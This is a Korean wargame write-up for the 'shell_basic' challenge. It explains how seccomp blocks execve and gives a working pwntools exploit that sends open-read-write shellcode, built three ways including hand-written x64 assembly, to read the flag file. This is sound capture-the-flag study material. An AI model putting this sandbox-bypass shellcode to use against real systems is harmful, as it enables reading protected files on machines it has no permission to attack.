---
title: "shell_basic"
date: 2026-12-01
summary: "shell_basic 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-01
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/shell_basic-429830f66e3d80a68fa7d5f03ae15a3d
---
# Structure
![main()](929303dbb3.png)
main() 함수는 mmap() 함수로 읽기, 쓰기, 실행이 가능한 메모리 공간을 만들어 매핑하고 banned_execve() 함수를 실행시킨다. 후에 입력받은 shellcode를 생성한 메모리 공간에 실행한다.
![banned_execve()](1f9d5b46c5.png)
banned_execve() 함수는 seccomp로 execve, execveat 시스템 콜을 금지하여 기본적인 쉘코드(execve(”/bin/sh”), execve()를 호출하는 system(”/bin/sh”) 쉘코드 등등 ,,,)을 실행할 수 없게 한다.
![checksec](5e38e4ba84.png)
카나리를 제외한 보호 기법들이 적용되어 있다.
# Vuln
기본적인 쉘코드는 실행이 안 되지만, 해당 함수를 우회하는 orw(open, read, write) 쉘코드를 통해 우회가 가능하다. <br>open(), read(), write() 시스템 콜은 seccomp로 제한하지 않았고, NX가 켜져 있음에도 mmap으로 rwx가 가능한 메모리 공간에서 실행해 orw 쉘코드로 실행이 가능하다.
# Exploit
```python
from pwn import *

context.arch = 'amd64'

# p = process('./shell_basic')
p = remote(HOST, PORT)
path = '/home/shell_basic/flag_name_is_loooooong'

# 방법 1
sc = shellcraft.cat(path)

# 방법 2
sc = shellcraft.open(path, 0)
sc += shellcraft.read('rax', 'rsp', 0x100)
sc += shellcraft.write(1, 'rsp', 0x100)

# 방법 3
sc = f'''
       {shellcraft.pushstr(path)}   /* 경로를 스택에 자동으로 맞춰서 push*/
       mov rdi, rsp         /* open 1번째 인자 = 경로 포인터 */
       xor esi, esi         /* flags=0 */
       mov eax, 2           /* SYS_open */
       syscall

       mov rdi, rax         /* fd (open 반환값) */
       mov rsi, rsp         /* buf */
       mov edx, 0x100
       xor eax, eax         /* SYS_read=0 */
       syscall

       mov edi, 1           /* stdout */
       mov eax, 1           /* SYS_write=1 */
       syscall
'''

shellcode = asm(sc)

p.sendline(shellcode)
p.interactive()
```
orw 쉘 코드를 대표적으로 3가지 방법으로 만들 수 있다.
## shellcraft.cat(’path’)
pwntools의 함수로 인자로 넣은 경로의 파일을 orw 기능을 통해 데이터를 읽어오는 함수이다.<br>이 방법이 가장 간편하고 쉬운 방법이다.
## shellcraft - open(), write(), write()
pwntools에 open(), write(), write() 함수들도 등록되어 있어 일반 syscall 처럼 인자 값을 넣으면 실행된다.
## write assembly
직접 어셈블리로 코딩하는 방식으로, x64 syscall은 rax에 호출할 함수의 syscall nr(number), 인자는 rdi, rsi. rdx, r10, r9, r8 순서로 저장하여 syscall opcode를 실행해준다.<br>x86은 syscall number는 eax에, 인자는 ebx, ecx, edx, esi, edi, ebp 순서로 저장하여 int 0x80 인터럽트를 일으켜 호출한다.<br>pushstr() 함수를 쓰지 않을 경우에는 직접 바이트를 리틀 엔디안으로 계산하여 push 해준다.
따라서 위 코드들을 실행시키면
![](868ce4eb7c.png)
플래그를 얻을 수 있다.
### Notes
x64 함수 호출 규약과 인자 순서가 비슷하지만, 4번째 인자 값은 rcx(함수 호출)↔r10(syscall) 차이가 있으며, syscall시에 rcx에 rip 값이 들어가기에 레지스터가 다르다.
x86 syscall 인자 순서는 b,c,d로 시작하게 외우면 편하다.
